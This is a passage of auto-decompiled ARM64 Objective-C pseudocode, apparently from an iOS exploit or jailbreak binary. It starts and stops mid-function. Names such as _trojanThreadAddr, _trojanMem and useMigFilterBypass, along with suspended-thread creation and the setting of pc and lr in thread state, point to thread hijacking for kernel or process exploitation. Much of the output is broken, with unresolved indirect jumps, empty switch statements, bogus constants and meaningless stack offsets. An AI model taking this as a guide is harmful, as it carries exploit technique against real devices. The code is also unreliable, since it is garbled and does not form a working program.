    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x300)) + 0x0));  /* unresolved indirect jump */  /* 0x1013c7ef8 */
    self->_trojanThreadAddr = t_7c5c;  /* 0x1013c7f04 */
    *(uint64_t *)(frame + 0x38) = self->_threadList;  /* 0x1013c7f0c */
    id r_7f1c = [0x4008000000000213 numberWithUnsignedLongLong:t_7c5c];  /* 0x1013c7f1c */
    uint64_t t_7f24 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_7f1c);  /* 0x1013c7f24 */
    *(uint64_t *)(frame + 0x28) = t_7f24;  /* 0x1013c7f2c */
    id r_7f38 = [self->_threadList addObject:t_7f24];  /* 0x1013c7f38 */
    _objc_release(t_7f24);  /* 0x1013c7f40 */
    *(uint64_t *)(frame + 0x38) = 0x1;  /* 0x1013c7f4c */
    *(uint64_t *)(frame + 0x60) = 0x1;  /* 0x1013c7f54 */
L_1013c7f58:;
    uint64_t t_7f6c = sub_1013e5c94(t_7c5c + (*(uint32_t *)(0x1020f883c)), @selector(addObject:), t_7f24, t_7c5c, useMigFilterBypass, 0xd2);  /* 0x1013c7f6c */
    *(uint64_t *)(frame + 0x474) = (t_7f6c == 0x0 ? 1 : 0);  /* 0x1013c7f78 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x330)) + (t_7f6c == 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c7f88 */
    /* 0x1013c7f98: ccmp w8, #3, #0, lt */
    /* 0x1013c7fa0: ccmp w8, #0, #0, lt */
    *(uint64_t *)(frame + 0x444) = 0x0;  /* 0x1013c7fa8 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x300)) + 0x0));  /* unresolved indirect jump */  /* 0x1013c7fb8 */
    *(uint64_t *)(frame + 0x464) = 0x0;  /* 0x1013c7fc8 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x320)) + 0x0));  /* unresolved indirect jump */  /* 0x1013c7fd8 */
    [self yH4nL9cP3v:useMigFilterBypass];  /* 0x1013c7fe8 */
    *(uint64_t *)(frame + 0x58) = 0x5;  /* 0x1013c7ffc */
    /* 0x1013c8000: ccmp w8, #3, #0, lt */
    /* 0x1013c8008: ccmp w8, #0, #0, lt */
    *(uint64_t *)(frame + 0x444) = 0x0;  /* 0x1013c8010 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x300)) + 0x0));  /* unresolved indirect jump */  /* 0x1013c8020 */
    *(uint64_t *)(frame + 0x60) = 0x0;  /* 0x1013c8024 */
    goto L_1013c7cb8;  /* 0x1013c8028 */
L_1013c802c:;
    goto L_1013c85e0;  /* 0x1013c802c */
L_1013c8030:;
    id r_8040 = [self->_threadList count:useMigFilterBypass];  /* 0x1013c8040 */
    *(uint64_t *)(frame + 0x434) = (r_8040 == 0x0 ? 1 : 0);  /* 0x1013c804c */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x2f0)) + (r_8040 == 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c805c */
    uint64_t t_8074 = sub_10100cb50(t_7914, (frame + 0x0) - 0x160, 0x1d4c0, 0x0, useMigFilterBypass, 0xd2);  /* 0x1013c8074 */
    *(uint64_t *)(frame + 0x414) = t_8074;  /* 0x1013c8078 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x2d0)) + t_8074));  /* unresolved indirect jump */  /* 0x1013c8088 */
    /* 0x1013c808c: movi v0.2d, #0000000000000000 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 + 0x20) = q0;  /* 0x1013c8090 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 + 0x28) = q0;  /* 0x1013c8090 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40) = q0;  /* 0x1013c8094 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 + 0x8) = q0;  /* 0x1013c8094 */
    _objc_retain(0x101931000);  /* 0x1013c80a4 */
    *(uint64_t *)(frame + 0xb8) = @selector(countByEnumeratingWithState:objects:count:);  /* 0x1013c80b0 */
    id r_80c0 = [0 countByEnumeratingWithState:(frame + 0x0) - 0x160 - 0x40 objects:(frame + 0x0) - 0x160 - 0x40 - 0x80 count:0x10];  /* 0x1013c80c0 */
    *(uint64_t *)(frame + 0x404) = (r_80c0 == 0x0 ? 1 : 0);  /* 0x1013c80cc */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x2c0)) + (r_80c0 == 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c80dc */
    uint64_t v8_8108 = ((*(uint64_t *)(*(uint64_t *)((frame + 0x0) - 0x160 - 0x40 + 0x10))) == (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 ? 1 : 0);  /* 0x1013c8108 */
    *(uint64_t *)(frame + 0x3d4) = v8_8108;  /* 0x1013c810c */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x290)) + v8_8108));  /* unresolved indirect jump */  /* 0x1013c811c */
    goto L_1013c85e0;  /* 0x1013c8120 */
L_1013c8124:;
    _memcpy((frame + 0x0) - 0x160 - 0x40 + 0x60, 0x40, 0x110);  /* 0x1013c8134 */
    /* 0x1013c8138: movi v0.2d, #0000000000000000 */
    *(uint64_t *)(0x0) = q0;  /* 0x1013c813c */
    *(uint64_t *)(0x0 + 0x8) = q0;  /* 0x1013c813c */
    *(uint64_t *)(0x0 + 0x20) = q0;  /* 0x1013c8140 */
    *(uint64_t *)(0x0 + 0x28) = q0;  /* 0x1013c8140 */
    uint64_t t_8148 = (uint64_t)_objc_retain(*(uint64_t *)((frame + 0x0) - 0x160 - 0x40 + 0xe58));  /* 0x1013c8148 */
    *(uint64_t *)(frame + 0x48) = @selector(countByEnumeratingWithState:objects:count:);  /* 0x1013c8154 */
    *(uint64_t *)(frame + 0x50) = t_8148;  /* 0x1013c8154 */
    id r_8164 = [t_8148 countByEnumeratingWithState:0x0 objects:(frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 count:0x10];  /* 0x1013c8164 */
    *(uint64_t *)(frame + 0x60) = r_8164;  /* 0x1013c8168 */
    *(uint64_t *)(frame + 0x384) = (r_8164 == 0x0 ? 1 : 0);  /* 0x1013c8174 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x240)) + (r_8164 == 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c8184 */
    *(uint64_t *)(frame + 0x58) = *(uint64_t *)(*(uint64_t *)(0x0 + 0x10));  /* 0x1013c81a4 */
    *(uint64_t *)(frame + 0x354) = ((*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) == (*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) ? 1 : 0);  /* 0x1013c81b0 */
    uint64_t v8_81b8 = *(uint64_t *)((*(uint64_t *)(t_791c + 0x210)) + ((*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) == (*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) ? 1 : 0));  /* 0x1013c81b8 */
    goto *(v8_81b8);  /* unresolved indirect jump */  /* 0x1013c81c0 */
L_1013c81c4:;
    ___stack_chk_fail(r_8164, @selector(countByEnumeratingWithState:objects:count:), 0x0);  /* 0x1013c81c4 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20) = (r_80c0 & 0x7fffffffff) - 0x4;  /* 0x1013c81d4 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 + 0x8) = 0;  /* 0x1013c81d4 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 + 0x10) = 0;  /* 0x1013c81d8 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 + 0x18) = 0;  /* 0x1013c81d8 */
    id r_8210 = objc_msgSend(0x101931000, (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110);  /* 0x1013c8210 */
    id r_8228 = [0x101931000 objectAtIndexedSubscript:(r_80c0 & 0x7fffffffff) - 0x4];  /* 0x1013c8228 */
    uint64_t t_8230 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_8228);  /* 0x1013c8230 */
    id r_8240 = [t_8230 dV2nQ5yH9b:(r_80c0 & 0x7fffffffff) - 0x4];  /* 0x1013c8240 */
    _objc_release(t_8230);  /* 0x1013c824c */
    /* 0x1013c8254: ccmp x20, #0, #4, eq */
    *(uint64_t *)(frame + 0x254) = (r_8210 != 0x0 ? 1 : 0);  /* 0x1013c825c */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x110)) + (r_8210 != 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c826c */
    goto L_1013c85e0;  /* 0x1013c8270 */
L_1013c8274:;
    id r_82a4 = objc_msgSend(self, (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110);  /* 0x1013c82a4 */
    *(uint64_t *)(frame + 0x234) = (r_82a4 == 0x0 ? 1 : 0);  /* 0x1013c82b0 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0xf0)) + (r_82a4 == 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c82c0 */
    uint64_t t_82d4 = sub_1013bdff8(*(uint64_t *)(t_8230 + 0x8), r_82a4, 0x64, 0x101fa0940, *(uint64_t *)(0x101931000 + 0x100), (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10);  /* 0x1013c82d4 */
    *(uint64_t *)(t_8230 + 0xe60) = t_82d4;  /* 0x1013c82d8 */
    *(uint64_t *)(frame + 0x214) = (t_82d4 == 0x0 ? 1 : 0);  /* 0x1013c82e4 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0xd0)) + (t_82d4 == 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c82f4 */
    id r_830c = [self jF8qR2vL5c:*(uint32_t *)(0x101931000) forThread:t_82d4 useMigFilterBypass:useMigFilterBypass];  /* 0x1013c830c */
    *(uint64_t *)(frame + 0x1f4) = r_830c;  /* 0x1013c8310 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0xb0)) + r_830c));  /* unresolved indirect jump */  /* 0x1013c8320 */
    uint64_t t_8338 = (uint64_t)_pthread_create_suspended_np(t_8230, 0x0, t_79f0, 0x0);  /* 0x1013c8338 */
    /* 0x1013c8344: ccmp x0, #0, #4, eq */
    *(uint64_t *)(frame + 0x1e4) = (t_8338 != 0x0 ? 1 : 0);  /* 0x1013c834c */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0xa0)) + (t_8338 != 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c835c */
    goto L_1013c85e0;  /* 0x1013c8360 */
L_1013c8364:;
    goto L_1013c85e0;  /* 0x1013c8364 */
L_1013c8368:;
    goto L_1013c85e0;  /* 0x1013c8368 */
L_1013c836c:;
    uint64_t t_836c = (uint64_t)_pthread_mach_thread_np(*(uint64_t *)(t_8230));  /* 0x1013c836c */
    self->_dummyThreadMach = t_836c;  /* 0x1013c8374 */
    *(uint64_t *)(frame + 0x1c4) = (t_836c == 0x0 ? 1 : 0);  /* 0x1013c8380 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x80)) + (t_836c == 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c8390 */
    uint64_t t_8394 = sub_101419098(t_836c, 0x0, t_79f0, 0x0, useMigFilterBypass, (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10);  /* 0x1013c8394 */
    uint64_t t_83a0 = sub_1013bdff8(t_8394, *(uint32_t *)(t_8230 + 0x38), t_79f0, 0x0, useMigFilterBypass, (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10);  /* 0x1013c83a0 */
    *(uint64_t *)(t_8230 + 0x40) = t_83a0;  /* 0x1013c83a4 */
    uint64_t t_83a8 = sub_101418eec(t_83a0, *(uint32_t *)(t_8230 + 0x38), t_79f0, 0x0, useMigFilterBypass, (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10);  /* 0x1013c83a8 */
    *(uint64_t *)(t_8230 + 0x48) = t_83a8;  /* 0x1013c83ac */
    /* 0x1013c83b8: ccmp x0, #0, #4, ne */
    *(uint64_t *)(frame + 0x1a4) = ((*(uint64_t *)(t_8230 + 0x40)) == 0x0 ? 1 : 0);  /* 0x1013c83c0 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x60)) + ((*(uint64_t *)(t_8230 + 0x40)) == 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c83d0 */
    _sleep(0x1);  /* 0x1013c83d8 */
    id r_83f0 = [self jF8qR2vL5c:*(uint32_t *)(0x101931000) forThread:self->_callThreadAddr useMigFilterBypass:useMigFilterBypass];  /* 0x1013c83f0 */
    *(uint64_t *)(frame + 0x184) = r_83f0;  /* 0x1013c83f4 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x40)) + r_83f0));  /* unresolved indirect jump */  /* 0x1013c8404 */
    goto L_1013c85e0;  /* 0x1013c8408 */
L_1013c840c:;
    id r_8440 = objc_msgSend(r_82a4, (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110);  /* 0x1013c8440 */
    *(uint8_t *)(r_82a4 + 0x10) = (r_8440 == 0x0 ? 1 : 0);  /* 0x1013c844c */
    *(uint8_t *)(r_82a4 + 0x11) = 0;  /* 0x1013c8450 */
    *(uint64_t *)(frame + 0x164) = (r_8440 == 0x0 ? 1 : 0);  /* 0x1013c8454 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x20)) + (r_8440 == 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c8464 */
    [r_82a4 wQ2mV7cJ5x:r_82a4 + 0x60];  /* 0x1013c847c */
    *(uint64_t *)(r_82a4 + 0xe68) = *(uint64_t *)(r_82a4 + 0xe60);  /* 0x1013c8484 */
    id r_84c0 = objc_msgSend(t_8230, r_82a4);  /* 0x1013c84c0 */
    *(uint64_t *)(t_8230 + 0xe40) = r_84c0;  /* 0x1013c84c4 */
    *(uint64_t *)(frame + 0x144) = (r_84c0 < 0x1 ? 1 : 0);  /* 0x1013c84d0 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c)) + (r_84c0 < 0x1 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c84e0 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10 - 0x10 - 0x30) = 0;  /* 0x1013c84f4 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10 - 0x10 - 0x30 + 0x8) = *(uint64_t *)(0x101931000);  /* 0x1013c84f4 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10 - 0x10 - 0x30 + 0x10) = 0xffffffff;  /* 0x1013c8508 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10 - 0x10 - 0x30 + 0x18) = 0xffffffff;  /* 0x1013c8508 */
    id r_8538 = objc_msgSend(t_8230, r_82a4);  /* 0x1013c8538 */
    *(uint64_t *)(t_8230 + 0xe48) = r_8538;  /* 0x1013c853c */
    *(uint64_t *)(frame + 0x114) = ((r_8538 + 0xffffffff) < 0xffffffff ? 1 : 0);  /* 0x1013c854c */
    if (((r_8538 + 0xffffffff) < 0xffffffff ) goto L_1013c85b4;  /* 0x1013c855c */
    goto L_1013c8560;  /* 0x1013c855c */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10 - 0x10 - 0x30 - 0x20) = r_8538;  /* 0x1013c8564 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10 - 0x10 - 0x30 - 0x20 + 0x8) = 0;  /* 0x1013c8564 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10 - 0x10 - 0x30 - 0x20 + 0x10) = *(uint64_t *)(0x101931000);  /* 0x1013c856c */
    id r_859c = objc_msgSend(0x101931000, r_82a4);  /* 0x1013c859c */
    *(uint8_t *)(0x101931000 + 0x1b8) = 0xffffffff;  /* 0x1013c85a8 */
    goto L_1013c7a8c;  /* 0x1013c85ac */
L_1013c85b0:;
    goto L_1013c85e0;  /* 0x1013c85b0 */
L_1013c85b4:;
    self->_trojanMem = 0;  /* 0x1013c85b8 */
    goto L_1013c85ec;  /* 0x1013c85c4 */
L_1013c85c8:;
    _pthread_cancel(*(uint64_t *)(frame + 0x0));  /* 0x1013c85d0 */
    goto L_1013c85e0;  /* 0x1013c85d4 */
L_1013c85d8:;
    _objc_release(r_82a4);  /* 0x1013c85dc */
L_1013c85e0:;
L_1013c85ec:;
    [self zN6cJ2wR8h:0xffffffff];  /* 0x1013c85ec */
    goto L_1013c7a88;  /* 0x1013c85f0 */
L_1013c85f4:;
    id r_8624 = [self cJ9sD4kV7n:0xffffffff functionName:0x201f9ffff functionPointer:*(uint64_t *)(0x101930000 + 0xf28) args:sp argCount:0xffffffff];  /* 0x1013c8624 */
    *(uint64_t *)(frame + 0x294) = (r_8624 == 0xffffffff ? 1 : 0);  /* 0x1013c8630 */
    goto *(*(uint64_t *)((*(uint64_t *)(0x101931000 + 0x150)) + (r_8624 == 0xffffffff ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c8640 */
L_1013c8644:;
    id r_8650 = objc_msgSend(*(uint64_t *)((*(uint64_t *)(0x0 + 0x8)) + 0x0), r_8210);  /* 0x1013c8650 */
    uint64_t t_8654 = sub_1013e0f30(r_8650, r_8210, 0xffffffff, 0x201f9ffff, *(uint64_t *)(0x101930000 + 0xf28), sp);  /* 0x1013c8654 */
    *(uint64_t *)(frame + 0x334) = (0xffffffff == r_8164 ? 1 : 0);  /* 0x1013c8670 */
    switch ((0xffffffff == r_8164 ? 1 : 0)) {  /* table 0x50000000 */  /* 0x1013c8680 */
    }
    *(uint64_t *)(frame + 0x354) = ((*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) == (*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) ? 1 : 0);  /* 0x1013c8698 */
    uint64_t v8_86a0 = dispatch_table_800000193f650[((*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) == (*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) ? 1 : 0)];  /* 0x1013c86a0 */
    goto *(v8_86a0);  /* unresolved indirect jump */  /* 0x1013c86a8 */
    id r_86bc = [t_8654 countByEnumeratingWithState:0x0 objects:(frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 count:0xffffffff];  /* 0x1013c86bc */
    *(uint64_t *)(frame + 0x60) = r_86bc;  /* 0x1013c86c0 */
    *(uint64_t *)(frame + 0x324) = (r_86bc == 0xffffffff ? 1 : 0);  /* 0x1013c86cc */
    switch ((r_86bc == 0xffffffff ? 1 : 0)) {  /* table 0x80000019311a8 */  /* 0x1013c86dc */
    }
    *(uint64_t *)(frame + 0x354) = ((*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) == (*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) ? 1 : 0);  /* 0x1013c8700 */
    uint64_t v8_8708 = dispatch_table_800000193f650[((*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) == (*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) ? 1 : 0)];  /* 0x1013c8708 */
    goto *(v8_8708);  /* unresolved indirect jump */  /* 0x1013c8710 */
    _objc_enumerationMutation(t_8148, @selector(countByEnumeratingWithState:objects:count:), 0x0);  /* 0x1013c8718 */
    goto L_1013c8644;  /* 0x1013c871c */
L_1013c8720:;
    _objc_release(t_8148);  /* 0x1013c8724 */
    uint64_t t_873c = sub_10100cb50(@selector(countByEnumeratingWithState:objects:count:), t_8230, 0xffffffff, 0xffffffff, 0xffffffff, sp);  /* 0x1013c873c */
    *(uint64_t *)(frame + 0x314) = t_873c;  /* 0x1013c8740 */
    switch (t_873c) {  /* table 0x50000000 */  /* 0x1013c8750 */
    }
    uint64_t t_875c = sub_10100cb8c(t_8230, t_8230 + 0xffffffff, 0xffffffff, 0xffffffff, 0xffffffff, sp);  /* 0x1013c875c */
    uint64_t t_8770 = sub_10100cb50(@selector(countByEnumeratingWithState:objects:count:), t_8230, 0xffffffff, 0xffffffff, 0xffffffff, sp);  /* 0x1013c8770 */
    *(uint64_t *)(frame + 0x2f4) = t_8770;  /* 0x1013c8774 */
    switch (t_8770) {  /* table 0x20 */  /* 0x1013c8784 */
    }
    uint64_t t_8794 = sub_101418ed8(*(uint64_t *)(@selector(countByEnumeratingWithState:objects:count:) + 0x8), t_8230, 0xffffffff, 0xffffffff, 0xffffffff, sp);  /* 0x1013c8794 */
    *(uint64_t *)(@selector(countByEnumeratingWithState:objects:count:) + 0x190) = t_8794;  /* 0x1013c8798 */
    *(uint64_t *)(@selector(countByEnumeratingWithState:objects:count:) + 0x178) = 0xffffffff;  /* 0x1013c87a4 */
    *(uint64_t *)(@selector(countByEnumeratingWithState:objects:count:) + 0x180) = 0xffffffff;  /* 0x1013c87a4 */
    *(uint8_t *)(@selector(countByEnumeratingWithState:objects:count:) + 0x170) = 0xffffffff;  /* 0x1013c87ac */
    *(uint64_t *)(frame + 0x2e4) = *(uint8_t *)(@selector(countByEnumeratingWithState:objects:count:) + 0x188);  /* 0x1013c87b4 */
    uint64_t v8_87bc = *(uint64_t *)((*(uint64_t *)(0x101931000 + 0x1a0)) + *(uint8_t *)(@selector(countByEnumeratingWithState:objects:count:) + 0x188));  /* 0x1013c87bc */
    goto *(v8_87bc);  /* unresolved indirect jump */  /* 0x1013c87c4 */
    uint64_t t_87d4 = (uint64_t)_memcpy((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110, 0xffffffff, 0xffffffff);  /* 0x1013c87d4 */
    id r_87f4 = [self mN4xK7pD9s:self->_trojanThreadAddr withState:(frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 pc:0xffffffff lr:0xffffffff];  /* 0x1013c87f4 */
    uint64_t t_8800 = sub_10100cb8c(0x0, (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110, self->_trojanThreadAddr, (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110, 0xffffffff, 0xffffffff);  /* 0x1013c8800 */
    *(uint64_t *)(frame + 0x2c4) = t_8800;  /* 0x1013c8804 */
    goto *(*(uint64_t *)((*(uint64_t *)(0x101931000 + 0x180)) + t_8800));  /* unresolved indirect jump */  /* 0x1013c8814 */
    goto L_1013c85e0;  /* 0x1013c8818 */
L_1013c881c:;
    *(uint64_t *)(r_82a4) = 0;  /* 0x1013c881c */
    *(uint64_t *)(frame + 0x750) = r_82a4;  /* 0x1013c8828 */
    *(uint64_t *)(frame + 0x758) = 0;  /* 0x1013c8828 */
    id r_8858 = [self vC3tH8qM2w:0x0 timeout:0xffffffff exceptionPort:@selector(countByEnumeratingWithState:objects:count:) lrMarker:0xffffffff functionName:0x201f9ffff functionPointer:*(uint64_t *)(0x101930000 + 0xf28) args:0x10193d000 argCount:*(uint64_t *)(0x101931000 + 0x1a0)];  /* 0x1013c8858 */
    *(uint64_t *)(frame + 0x2a4) = (r_8858 == 0xffffffff ? 1 : 0);  /* 0x1013c8868 */
    goto *(*(uint64_t *)((*(uint64_t *)(0x101931000 + 0x150)) + (r_8858 == 0xffffffff ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c8878 */
    uint64_t t_888c = sub_1013bc880(*(uint64_t *)((*(uint64_t *)(frame + 0xc0)) + 0xe68), 0xffffffff, 0xffffffff, 0xffffffff, @selector(countByEnumeratingWithState:objects:count:), 0xffffffff);  /* 0x1013c888c */
    *(uint64_t *)(frame + 0x284) = (t_888c == 0xffffffff ? 1 : 0);  /* 0x1013c8898 */
    goto *(*(uint64_t *)((*(uint64_t *)(0x101931000 + 0x130)) + (t_888c == 0xffffffff ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c88a8 */
    goto L_1013c85e0;  /* 0x1013c88ac */
L_1013c88b0:;
    id r_88bc = objc_msgSend(*(uint64_t *)((*(uint64_t *)(@selector(countByEnumeratingWithState:objects:count:) + 0x8)) + 0x0), (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110);  /* 0x1013c88bc */
    uint64_t t_88c0 = sub_1013e0f30(r_88bc, (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110, 0xffffffff, 0xffffffff, @selector(countByEnumeratingWithState:objects:count:), 0xffffffff);  /* 0x1013c88c0 */
    *(uint64_t *)(frame + 0x3c4) = (0xffffffff == t_8230 ? 1 : 0);  /* 0x1013c88d8 */
    switch ((0xffffffff == t_8230 ? 1 : 0)) {  /* table 0x8000001940f10 */  /* 0x1013c88e8 */
    }
    uint64_t v8_88f8 = ((*(uint64_t *)(*(uint64_t *)(@selector(countByEnumeratingWithState:objects:count:) + 0x10))) == (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 ? 1 : 0);  /* 0x1013c88f8 */
    *(uint64_t *)(frame + 0x3e4) = v8_88f8;  /* 0x1013c88fc */
    switch (v8_88f8) {  /* table 0x8000001941130 */  /* 0x1013c8910 */
    }
    id r_8928 = objc_msgSend(r_82a4, 0x101fa2ae0);  /* 0x1013c8928 */
    *(uint64_t *)(frame + 0x3b4) = (r_8928 == 0xffffffff ? 1 : 0);  /* 0x1013c8934 */
    switch ((r_8928 == 0xffffffff ? 1 : 0)) {  /* table 0x800900000015b2c8 */  /* 0x1013c8944 */
    }
    uint64_t v8_8968 = ((*(uint64_t *)(*(uint64_t *)(@selector(countByEnumeratingWithState:objects:count:) + 0x10))) == (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 ? 1 : 0);  /* 0x1013c8968 */
    *(uint64_t *)(frame + 0x3e4) = v8_8968;  /* 0x1013c896c */
    switch (v8_8968) {  /* table 0x8000001941130 */  /* 0x1013c897c */
    }
    _objc_enumerationMutation(r_82a4, 0x101fa2ae0, @selector(countByEnumeratingWithState:objects:count:));  /* 0x1013c8984 */
    goto L_1013c88b0;  /* 0x1013c898c */
}

- (id)initG7qV2nK9s:(id)initG7qV2nK9s useMigFilterBypass:(BOOL)useMigFilterBypass
{
    uint8_t frame[0xa0];
    uint64_t r_8fc8;
    uint64_t r_8ff0;
    uint64_t r_9004;
    uint64_t r_901c;
    uint64_t r_9048;
    uint64_t t_9050;
    uint64_t t_90ec;
    uint64_t t_90f4;
    uint64_t t_910c;
L_1013c8cfc:;
    *(uint64_t *)(frame + 0x88) = 0x101fa5610;  /* 0x1013c8d2c */
    *(uint64_t *)(frame + 0x84) = ((*(uint32_t *)(0x102083f2c)) == 0x0 ? 1 : 0);  /* 0x1013c8d44 */
    *(uint64_t *)(frame + 0x78) = 0x101fa2ae0;  /* 0x1013c8d58 */
    *(uint64_t *)(frame + 0x74) = 0x199;  /* 0x1013c8d60 */
    *(uint64_t *)(frame + 0x68) = 0x101fa5620;  /* 0x1013c8d6c */
    *(uint64_t *)(frame + 0x58) = 0x101fa2ae0;  /* 0x1013c8d70 */
    *(uint64_t *)(frame + 0x54) = 0x1a1;  /* 0x1013c8d78 */
    *(uint64_t *)(frame + 0x48) = 0x101fa5630;  /* 0x1013c8d84 */
    *(uint64_t *)(frame + 0x38) = 0x101fa2ae0;  /* 0x1013c8d88 */
    *(uint64_t *)(frame + 0x34) = 0x1a1;  /* 0x1013c8d8c */
    *(uint64_t *)(frame + 0x28) = 0x101fa2ae0;  /* 0x1013c8d90 */
    *(uint64_t *)(frame + 0x24) = 0x1a2;  /* 0x1013c8d98 */
    *(uint64_t *)(frame + 0x18) = 0x101fa2ae0;  /* 0x1013c8d9c */
    *(uint64_t *)(frame + 0x14) = 0x1a1;  /* 0x1013c8da0 */
    if (((*(uint32_t *)(0x102083f2c)) == 0x0 ) goto L_1013c8dac;  /* 0x1013c8da8 */
    goto L_1013c8f94;  /* 0x1013c8da8 */
    *(uint8_t *)(0x101fa09f0) = (0x2b | ~ 0x86) & 0xd6;  /* 0x1013c8dd4 */
    *(uint8_t *)(0x101fa09f0 + 0x1) = (0x19 & ~ 0x7c) | 0x64;  /* 0x1013c8df0 */
